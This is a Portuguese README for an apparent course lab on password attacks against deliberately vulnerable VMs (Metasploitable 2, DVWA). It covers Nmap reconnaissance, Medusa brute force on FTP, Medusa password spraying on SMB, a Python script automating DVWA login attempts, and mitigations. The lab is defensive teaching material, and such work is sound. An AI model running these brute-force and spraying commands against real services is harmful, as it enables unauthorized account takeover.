# Desafio-DIO
Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

# Laboratório de Ethical Hacking — Ataques de Força Bruta com Kali Linux e Medusa

## 1. Sobre o projeto

Este projeto tem como objetivo implementar e documentar um laboratório controlado de segurança da informação, utilizando Kali Linux, Medusa, Metasploitable 2 e DVWA.

O laboratório simula cenários de ataques de autenticação para compreender como funcionam ataques de força bruta, password spraying e tentativas automatizadas de autenticação em aplicações web.

Além da exploração controlada das vulnerabilidades, o projeto apresenta mecanismos de identificação, validação e mitigação desses ataques.

**Objetivos principais:**

- Configurar máquinas virtuais em uma rede isolada.
- Identificar serviços vulneráveis utilizando Nmap.
- Simular ataques de força bruta contra FTP.
- Automatizar tentativas de autenticação no DVWA.
- Simular password spraying em SMB.
- Realizar enumeração de usuários.
- Analisar os resultados dos testes.
- Documentar medidas preventivas.

> Aviso: todos os endereços IP, usuários, senhas e resultados apresentados neste documento são fictícios e destinados exclusivamente a um laboratório autorizado. Os resultados são exemplos simulados, não evidências de execução real.

---

## 2. Arquitetura do laboratório

O ambiente proposto utiliza as seguintes máquinas virtuais:

| Máquina | Função | Endereço IP |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo FTP e SMB | 192.168.56.20 |
| DVWA | Aplicação web vulnerável | 192.168.56.30 |

A terceira máquina é opcional, mas recomendada para manter o ambiente web separado do Metasploitable 2.

### Configuração de rede

VirtualBox:

1. Abrir as configurações da máquina virtual.
2. Acessar a seção Rede.
3. Selecionar Adaptador 1.
4. Habilitar a placa de rede.
5. Selecionar Host-only Adapter.
6. Selecionar a mesma rede para todas as máquinas.
7. Confirmar que as máquinas conseguem se comunicar.

A rede deverá permanecer isolada, sem encaminhamento de portas para a internet.

### Verificação de conectividade

No Kali Linux:

```bash
ip addr
```

Testar comunicação com o Metasploitable:

```bash
ping -c 4 192.168.56.20
```

Resultado ilustrativo:

```text
PING 192.168.56.20
64 bytes from 192.168.56.20
64 bytes from 192.168.56.20
64 bytes from 192.168.56.20

--- 192.168.56.20 ping statistics ---
4 packets transmitted
4 received
0% packet loss
```

Resultado esperado: comunicação estabelecida entre as máquinas.

---

## 3. Preparação do Kali Linux

Atualização dos pacotes:

```bash
sudo apt update
sudo apt upgrade -y
```

Instalação das ferramentas:

```bash
sudo apt install medusa nmap python3 python3-requests -y
```

Verificação do Medusa:

```bash
medusa -h
```

Verificação do Nmap:

```bash
nmap --version
```

Verificação do Python:

```bash
python3 --version
```

### Ferramentas utilizadas

| Ferramenta | Finalidade |
|---|---|
| Kali Linux | Sistema operacional de testes |
| Medusa | Auditoria automatizada de autenticação |
| Nmap | Reconhecimento de serviços |
| Python | Automação do teste web |
| DVWA | Aplicação web vulnerável |
| Metasploitable 2 | Ambiente vulnerável para testes |

---

## 4. Criação das wordlists

Foram propostas wordlists pequenas, compostas exclusivamente por contas fictícias do laboratório.

Criar diretório:

```bash
mkdir -p ~/laboratorio-medusa/wordlists
cd ~/laboratorio-medusa
```

### Lista de usuários

Arquivo: `wordlists/usuarios.txt`

```text
vini
vini1
vini2
vini3
```

### Lista de senhas

Arquivo: `wordlists/senhas.txt`

```text
SenhaIncorreta123
TesteIncorreto456
SenhaLab2026
```

### Senha utilizada no cenário de password spraying

Arquivo: `wordlists/senha_spray.txt`

```text
SenhaLab2026
```

Essas listas são pequenas e fictícias. Não representam credenciais reais.

---

## 5. Etapa 01 — Reconhecimento com Nmap

O primeiro procedimento consiste em identificar os serviços disponibilizados pela máquina Metasploitable 2.

Comando:

```bash
nmap -sV -sC -p 21,139,445 192.168.56.20
```

Parâmetros:

- `-sV`: identifica versões dos serviços.
- `-sC`: executa scripts padrão de reconhecimento.
- `-p`: define as portas verificadas.

### Resultado ilustrativo

```text
Starting Nmap

PORT    STATE SERVICE VERSION
21/tcp  open  ftp     vsftpd
139/tcp open  netbios Samba
445/tcp open  netbios Samba

Service detection performed.
Nmap done.
```

### Análise

O resultado demonstra a presença de:

- FTP na porta 21.
- NetBIOS na porta 139.
- SMB na porta 445.

Esses serviços serão utilizados nos cenários seguintes.

**Conclusão da etapa:** o reconhecimento permitiu identificar os serviços que serão avaliados no laboratório.

---

## 6. Etapa 02 — Simulação de força bruta em FTP

### Objetivo

Demonstrar como uma ferramenta automatizada pode testar combinações de usuários e senhas em um serviço FTP.

Ferramenta: Medusa.

Módulo: FTP.

### Preparação do alvo

No Metasploitable 2, devem existir contas de teste autorizadas, com credenciais fictícias.

Exemplo de conta de laboratório:

```text
Usuário: vini
Senha: SenhaLab2026
```

### Comando de auditoria

Para uma execução real, somente no FTP isolado do laboratório, com as wordlists criadas e autorização para testar a conta:

```bash
medusa -h 192.168.56.20 \
-M ftp \
-U wordlists/usuarios.txt \
-P wordlists/senhas.txt \
-t 1 \
-f
```

Parâmetros:

- `-h`: endereço do servidor.
- `-M ftp`: módulo FTP.
- `-U`: arquivo de usuários.
- `-P`: arquivo de senhas.
- `-t 1`: limita a execução a uma tarefa simultânea.
- `-f`: interrompe após encontrar uma credencial válida.

### Resultado ilustrativo

```text
Medusa v2.x

ACCOUNT CHECK:
[FTP] Host: 192.168.56.20
[FTP] Username: vini
[FTP] Password: SenhaLab2026

SUCCESS: Authentication accepted.

ACCOUNT FOUND:
vini : SenhaLab2026
```

### Validação

A validação pode ser feita com um cliente FTP, exclusivamente no ambiente de laboratório:

```bash
ftp 192.168.56.20
```

Informar as credenciais de teste autorizadas.

Resultado esperado:

```text
Connected to 192.168.56.20
Name: vini
Password:
230 Login successful.
```

### Análise

O cenário demonstra que senhas fracas ou previsíveis podem facilitar a descoberta de credenciais.

O problema não está somente na ferramenta utilizada, mas também na ausência de políticas adequadas de autenticação e proteção contra tentativas repetidas.

---

## 7. Etapa 03 — Automação de tentativas de autenticação no DVWA

### Objetivo

Demonstrar como aplicações web com mecanismos de autenticação vulneráveis podem ser expostas a tentativas automatizadas de login.

Aplicação: Damn Vulnerable Web Application (DVWA).

Módulo: Brute Force.

### Preparação

Instalar e configurar o DVWA em uma máquina isolada.

Acessar:

```text
http://192.168.56.30/
```

Realizar a configuração inicial pelo painel da aplicação.

Selecionar o nível de segurança Low exclusivamente para o exercício.

Criar ou utilizar uma conta fictícia de laboratório.

### Automação controlada com Python

Criar o arquivo:

`dvwa_teste.py`

O exemplo abaixo realiza somente três tentativas de autenticação contra o endpoint local de demonstração do DVWA. Ele utiliza uma sessão própria e não segue redirecionamentos automaticamente.

```python
import requests

URL = "http://192.168.56.30/vulnerabilities/brute/"

usuarios = [
    ("vini", "SenhaErrada123"),
    ("vini1", "SenhaErrada456"),
    ("vini2", "SenhaLab2026")
]

sessao = requests.Session()

# Inicializa a sessão no DVWA.
sessao.get(URL, timeout=5)

for usuario, senha in usuarios:
    parametros = {
        "username": usuario,
        "password": senha,
        "Login": "Login"
    }

    resposta = sessao.get(
        URL,
        params=parametros,
        allow_redirects=False,
        timeout=5
    )

    print("Usuário:", usuario)
    print("Código HTTP:", resposta.status_code)

    if "Welcome to the password protected area" in resposta.text:
        print("Resultado: autenticação aceita")
    else:
        print("Resultado: autenticação não confirmada")

    print("-" * 35)
```

Observação: o exemplo pressupõe o endpoint padrão do módulo Brute Force do DVWA em nível Low. A execução exige uma sessão válida e uma configuração compatível da aplicação.

### Execução

```bash
python3 dvwa_teste.py
```

### Resultado ilustrativo

```text
Usuário: vini
Código HTTP: 200
Resultado: autenticação não confirmada

-----------------------------------

Usuário: vini1
Código HTTP: 200
Resultado: autenticação não confirmada

-----------------------------------

Usuário: vini2
Código HTTP: 200
Resultado: autenticação aceita
```

### Análise

O exemplo demonstra que o código HTTP 200, isoladamente, não significa que a autenticação foi bem-sucedida.

É necessário verificar o conteúdo da resposta e os indicadores específicos de autenticação da aplicação.

Em uma aplicação vulnerável, a ausência de controles como limitação de tentativas, bloqueio temporário e monitoramento pode facilitar ataques automatizados.

---

## 8. Etapa 04 — Enumeração de usuários SMB

### Objetivo

Identificar informações disponibilizadas pelo serviço SMB e compreender como a enumeração de usuários pode auxiliar na avaliação da segurança.

Máquina alvo: Metasploitable 2.

Porta: 445.

### Reconhecimento

```bash
nmap -p 445 --script smb-os-discovery 192.168.56.20
```

Para verificar a configuração do serviço e os recursos compartilhados:

```bash
nmap -p 139,445 --script smb-enum-shares 192.168.56.20
```

### Resultado ilustrativo

```text
PORT    STATE SERVICE
445/tcp open  microsoft-ds

Host script results:
| smb-os-discovery:
|   OS: Unix
|   Computer name: metasploitable
|   NetBIOS computer name: METASPLOITABLE
```

### Análise

O serviço SMB pode expor informações sobre o sistema, compartilhamentos e configurações de acesso.

A exposição desnecessária dessas informações aumenta a superfície de ataque.

A enumeração de usuários deve ser realizada somente sobre contas de teste previamente autorizadas.

---

## 9. Etapa 05 — Password spraying em SMB

### Objetivo

Compreender a diferença entre força bruta tradicional e password spraying.

**Força bruta tradicional:** testa diversas senhas contra uma conta ou várias contas.

**Password spraying:** testa uma senha específica contra diferentes contas.

Neste laboratório, será utilizada uma única senha fictícia, previamente configurada como credencial de teste.

### Wordlist utilizada

Arquivo: `wordlists/senha_spray.txt`

```text
SenhaLab2026
```

A lista de usuários:

```text
vini
vini1
vini2
vini3
```

### Procedimento

O teste de password spraying deve ser executado somente com contas de laboratório previamente criadas e uma senha de teste autorizada.

O módulo SMB NT do Medusa é utilizado para a auditoria de autenticação SMB/NTLM.

Comando de referência:

```bash
medusa -M smbnt -h 192.168.56.20 \
-U wordlists/usuarios.txt \
-P wordlists/senha_spray.txt \
-t 1
```

O teste deve ser limitado às contas fictícias e interrompido caso o serviço apresente bloqueios ou instabilidade.

### Resultado ilustrativo

```text
Medusa SMBNT

Host: 192.168.56.20

Usuário: vini
Resultado: autenticação não confirmada

Usuário: vini1
Resultado: autenticação não confirmada

Usuário: vini2
Resultado: autenticação aceita

Usuário: vini3
Resultado: autenticação não confirmada
```

### Análise

O cenário demonstra como a reutilização de senhas entre diferentes contas pode representar um risco.

Uma única senha fraca ou compartilhada entre usuários pode comprometer mais de uma conta.

---

## 10. Etapa 06 — Comparação dos cenários

| Cenário | Serviço | Técnica | Resultado ilustrativo |
|---|---|---|---|
| 01 | FTP | Força bruta | Credencial de teste identificada |
| 02 | DVWA | Automação web | Uma autenticação aceita |
| 03 | SMB | Enumeração | Informações do serviço identificadas |
| 04 | SMB | Password spraying | Uma conta de teste validada |

### Principais aprendizados

1. Serviços expostos precisam ser identificados e monitorados.
2. Senhas previsíveis aumentam o risco de comprometimento.
3. Aplicações web precisam de mecanismos de proteção contra tentativas repetidas.
4. O compartilhamento de senhas entre usuários representa um risco.
5. A enumeração de usuários pode facilitar ataques direcionados.
6. A auditoria periódica contribui para a identificação de vulnerabilidades.

---

## 11. Etapa 07 — Recomendações de mitigação

### FTP

- Preferir SFTP ou FTPS.
- Desabilitar autenticação anônima.
- Utilizar senhas fortes.
- Restringir o acesso por endereço IP.
- Monitorar tentativas de autenticação.
- Desabilitar serviços FTP que não sejam necessários.

### DVWA e aplicações web

- Implementar limitação de tentativas.
- Aplicar bloqueios temporários progressivos.
- Utilizar autenticação multifator quando aplicável.
- Monitorar tentativas de login.
- Implementar proteção contra automação abusiva.
- Utilizar HTTPS.
- Adotar mensagens de erro que não revelem informações desnecessárias.
- Utilizar mecanismos de detecção de comportamento anormal.

### SMB

- Desabilitar SMBv1.
- Restringir o acesso às portas 139 e 445.
- Exigir autenticação adequada.
- Desabilitar contas desnecessárias.
- Utilizar senhas individuais e fortes.
- Evitar reutilização de credenciais.
- Aplicar políticas de bloqueio e monitoramento.
- Restringir compartilhamentos e permissões.

### Medidas gerais

- Implementar políticas de senhas.
- Utilizar autenticação multifator.
- Monitorar logs de autenticação.
- Realizar auditorias periódicas.
- Manter sistemas atualizados.
- Aplicar o princípio do menor privilégio.

---

## 12. Estrutura final do repositório

```text
laboratorio-ethical-hacking/
│
├── README.md
│
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── senha_spray.txt
│
├── scripts/
│   └── dvwa_teste.py
│
├── evidencias/
│   ├── 01-reconhecimento-nmap.txt
│   ├── 02-teste-ftp.txt
│   ├── 03-teste-dvwa.txt
│   ├── 04-enumeracao-smb.txt
│   └── 05-password-spraying.txt
│
└── documentacao/
    ├── arquitetura.md
    ├── analise-resultados.md
    └── mitigacoes.md
```

